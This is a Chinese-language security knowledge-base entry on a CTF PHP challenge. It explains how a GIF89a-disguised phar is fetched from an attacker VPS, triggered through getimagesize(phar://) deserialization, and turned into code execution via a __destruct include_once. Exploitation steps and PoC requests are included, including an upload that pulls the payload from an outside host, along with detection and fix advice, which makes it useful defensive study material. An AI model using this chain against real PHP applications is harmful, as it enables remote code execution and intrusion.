---
id: web-php-deserialization-phar-getimagesize-sandbox-upload-include-once-rce
title: PHP phar getimagesize 触发：SSRF 上传 GIF89a 伪装的 phar 作 avatar.gif 到 md5 沙箱，check 模式 getimagesize(phar://) 反序列化元数据，__destruct include_once 属性路径执行代码
type: scenario
domain: web
path: web/php/deserialization
technique: phar-getimagesize-gif89a-upload-include-once-destruct-rce
tags:
- php
- phar
- deserialization
- getimagesize
- include-once
- destruct
- ssrf
- file-upload
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1396
  verified_at: '2026-12-19T22:48:57+08:00'
  notes: 已对照原文源码与成功响应截图核对 phar 上传、getimagesize(phar://) 触发与 __destruct include_once；原文未给 CVE/受影响版本
url: /docs/web/php/deserialization/web-php-deserialization-phar-getimagesize-sandbox-upload-include-once-rce/
draft: false
kb_aliases:
- getimagesize 触发 phar 反序列化
- GIF89a 伪装 phar 上传
- __destruct include_once 包含
- phar 元数据 include_once
- avatar.gif phar 上传
- 沙箱 phar 触发文件包含
- include_once 文件路径黑名单
---

## 一句话结论

一个带上传/检查/移动模式的 PHP 题目：`check` 模式对 `$_GET['c']` 直接 `getimagesize($file_path)`，黑名单只拦以 `phar/ftp/php/zlib/data/glob/...` 开头或含 `file` 的串；`upload` 模式用 `file_get_contents($_GET['url']."/avatar.gif")`（要求 `http(s)` 开头、前 6 字节 `GIF89a`）把攻击者 VPS 上 GIF89a 前缀的 phar 写进沙箱 `avatar.gif`，再让 `getimagesize` 打开 `phar://.../avatar.gif` 触发 phar 元数据反序列化；元数据里放一个 `__destruct` 中 `include_once($this->file_path)` 的自定义类，即可在不依赖应用自身 `unserialize` 的情况下获得文件包含（请求收尾析构时执行、回显带出 flag）。

## 原理

- **源码要点（原文完整贴出）**：
  - 入口先 ``$SECRET = `../read_secret`;``，再算 `$SANDBOX = "../data/" . md5($SECRET . $_SERVER["REMOTE_ADDR"])`、`$FILEBOX = "../file/" . md5(<固定串> . REMOTE_ADDR)` 并各自 `@mkdir`。
  - 首次访问无 `session-data` cookie 时：`$data = serialize(new User($SANDBOX)); $hmac = hash_hmac("md5", $data, $SECRET); setcookie("session-data", "$data-----$hmac")`；`User` 只有一个 `public $avatar` 属性。
  - `check_session()`：把 cookie 按 `-----` 拆成 `$data`/`$hmac`，`hash_equals(hash_hmac("md5", $data, $SECRET), $hmac)` 通过后 `unserialize($data)`，要求 `isset($data->avatar)`，返回 `$data->avatar`（即 `$SANDBOX`）。
  - `upload($path)`：`$_GET['url']` 需匹配 `/^(http|https).*/i`；`$data = file_get_contents($_GET['url'] . "/avatar.gif")`，`substr($data, 0, 6) !== "GIF89a"` 就 die；否则 `file_put_contents($path . "/avatar.gif", $data)`。
  - `check($path)`：若带 `$_GET['c']`，先 `preg_match('/^(ftp|php|zlib|data|glob|phar|ssh2|rar|ogg|expect)(.|\s)*|(.|\s)*(file)(.|\s)*/i', $_GET['c'])`，命中 die("Hacker Hacker Hacker")，否则 `$file_path = $_GET['c']; @getimagesize($file_path);`；不带 `c` 时 `@getimagesize($path."/avatar.gif")`。
  - `show($path)` 回显 `$path/avatar.gif`；`move($source,$dest)` 对 `$source` 做更严正则（含 `\.\.`、`data`、`file`、`www`、`phar` 等）后 `copy` 到 `$FILEBOX/$dest`。
  - 自定义类（原文类名带署名）：`protected $file_path; function __destruct(){ if(preg_match('/(log|etc|session|proc|read_secret|history|class)/i', $this->file_path)) die(...); include_once($this->file_path); }`。
  - 路由：`$_GET["m"]` 为 `upload`/`show`/`check` 时先 `check_session()` 取 `$path` 再调对应函数；`move` 用 `$_GET['source']`/`$_GET['dest']`；其他值 `highlight_file(__FILE__)`。
- **为什么能成**：
  1. `phar://` 流一被打开，PHP 就解析 phar 的 manifest 并对 metadata 做 `unserialize`（经典 phar 反序列化）；`getimagesize()` 恰好接受 `phar://` 路径并打开它，触发点就是 `$_GET['c']`，不需要应用自己的 `unserialize` 入口。
  2. 上传只校验「URL 以 http(s) 开头」和「内容前 6 字节 GIF89a」，所以把 VPS 上 `GIF89a` 开头的 phar 命名 `avatar.gif`，`m=upload&url=http://<vps>` 一次 SSRF `file_get_contents` 就把它写进 `$SANDBOX/avatar.gif`。
  3. 该 phar 被 `phar://…/avatar.gif` 打开后，metadata 里的自定义类对象被实例化，请求结束销毁对象时 `__destruct` 对 `file_path` 过黑名单（只拦 `log|etc|session|proc|read_secret|history|class` 子串）后 `include_once($this->file_path)`——把「phar 元数据反序列化」转成「任意文件包含」，被包含文件里的 PHP 代码被执行。
  4. 原文自述链：上传 phar 改名 avatar.gif → 传到 VPS → upload 上去 → check 时 `getimagesize($file_path)` 触发反序列化 → 包含进来执行命令；原文提到「绕过正则」引用了外部博客的写法，但未在正文展开具体 payload。
- **截图细节**：成功响应先出现 `getimagesize` 失败时的 `Width is ： px<br>Height is ： px<br>`，随后才是 include 出来的内容（以 `GIF89a` 开头）并带出 flag——说明 `die()` 输出之后、请求收尾销毁 phar 元数据对象时才触发 `__destruct`。
- **沙箱路径来源**：`$SANDBOX` 是 `md5($SECRET.IP)` 不可直接计算，但服务端下发的 `session-data` cookie 是 `serialize(new User($SANDBOX))` 与 HMAC 的明文拼接（未加密），其中 `avatar` 属性就是沙箱相对路径，可直接读出（原文未说明如何取得路径，此为源码推得）。

## 触发条件

- 应用把用户可控输入传给会打开 `phar://` 流的文件函数（本题 `$_GET['c']` → `getimagesize`）；
- 前置校验只拦部分 scheme 的黑名单/正则，存在能送进 `phar://` 的旁路写法（或另有绕过）；
- 能把 `GIF89a` 前缀的 phar 放到 `phar://` 可指向的路径（本题经 http(s) 拉取后写入沙箱 `avatar.gif`）；
- 存在带 `__destruct`（或其它魔术方法）且能把元数据属性当文件路径 `include` 的类。

## 利用步骤

1. 读源码确认 `m` 路由与 `check_session()` 的 cookie 结构；带默认 `session-data` cookie 请求一次，取 `O:4:"User":1:{s:6:"avatar";s:..:"../data/<md5>";}-----<hmac>` 里的 `<md5>` 即得自己的沙箱路径。
2. 本地生成 phar：stub 前加 `GIF89a`，metadata 放自定义类对象（`file_path` 指向要包含的路径，如沙箱内可写文件），产物命名 `avatar.gif` 放到 VPS。
3. `GET /<entry>.php?m=upload&url=http://<vps>`：服务端拉 `http://<vps>/avatar.gif`，前 6 字节 `GIF89a` 过检后写入 `$SANDBOX/avatar.gif`。
4. `GET /<entry>.php?m=check&c=<绕过 scheme 正则的 phar://…/avatar.gif 写法>`：让 `getimagesize` 打开 phar 流，metadata 反序列化。
5. 请求收尾析构时 `__destruct` 过黑名单后 `include_once($file_path)`，被包含文件中的 PHP 代码执行；响应在 `Width is ： px / Height is ： px` 之后输出 include 内容与 flag。

## PoC

```text
# 1) 默认 Cookie 里直接读出沙箱路径
Cookie: session-data=O:4:"User":1:{s:6:"avatar";s:24:"../data/<md5>";}-----<hmac>

# 2) 让服务端把 VPS 上的 GIF89a 前缀 phar 拉进沙箱（/avatar.gif 为 phar）
GET /<entry>.php?m=upload&url=http://<vps> HTTP/1.1
Host: <target>

# 3) check 模式把 phar:// 送进 getimagesize（原文以外部博客的绕正则手法处理，未贴出具体串）
GET /<entry>.php?m=check&c=<绕过 (phar|...)|(file) 正则的 phar://../data/<md5>/avatar.gif 写法> HTTP/1.1
Host: <target>

# 响应顺序：Width is ： px<br>Height is ： px<br><include 内容（以 GIF89a 开头）> … flag
```

## 变体与关联

- 关联：[[web-php-deserialization-magento-wysiwyg-directive-phar-getimagesize]]（getimagesize 触发 phar 的另一组件场景）、[[web-php-deserialization-xunruicms-qrcode-getimagesize-phar-ci4-system]]、[[web-php-deserialization-phar-read-uploaded-image-pop-chain]]（上传图片改后缀再 phar 触发）。
- 变体：触发函数可换 `file_exists`/`is_dir`/`filesize` 等任何打开流的文件函数；`GIF89a` 只是本题 upload 的检查，其它题可用真实图片头或 phar stub 变形绕内容检查（见 [[web-php-deserialization-phar-gif8-stub-inner-php-suffix-bypass]]）。
- 修复：对用户可控路径做 scheme 白名单（拒绝 `://`）并 `realpath` 限定在沙箱内；不要对用户输入调 `getimagesize`；升级 PHP 8+（phar 元数据不再自动反序列化）；`unserialize` 加 `allowed_classes` 白名单；别把沙箱路径等内部信息明文放进 cookie。

## 检测与防御

- 检测：请求参数出现 `://`（尤其 `phar`）、`m=upload` 后紧跟 `m=check` 且 `url` 指向外网、`c` 值含编码/换行等异常；沙箱目录里 `avatar.gif` 头部 `GIF89a` 后出现 `<?php __HALT_COMPILER` 特征；响应在 `die` 文本之后继续输出内容（析构期 include）。
- 防御：文件函数入参禁止用户可控的流包装器（白名单 + 拒绝 `://`）；确需读文件时先 `realpath` 并校验 `os.path.commonpath` 类前缀；关闭非必要扩展（不需要 phar 时）；升级 PHP 8+ 或禁用 phar metadata 自动反序列化；上传目录禁止脚本执行（`open_basedir`、`disable_functions`）。
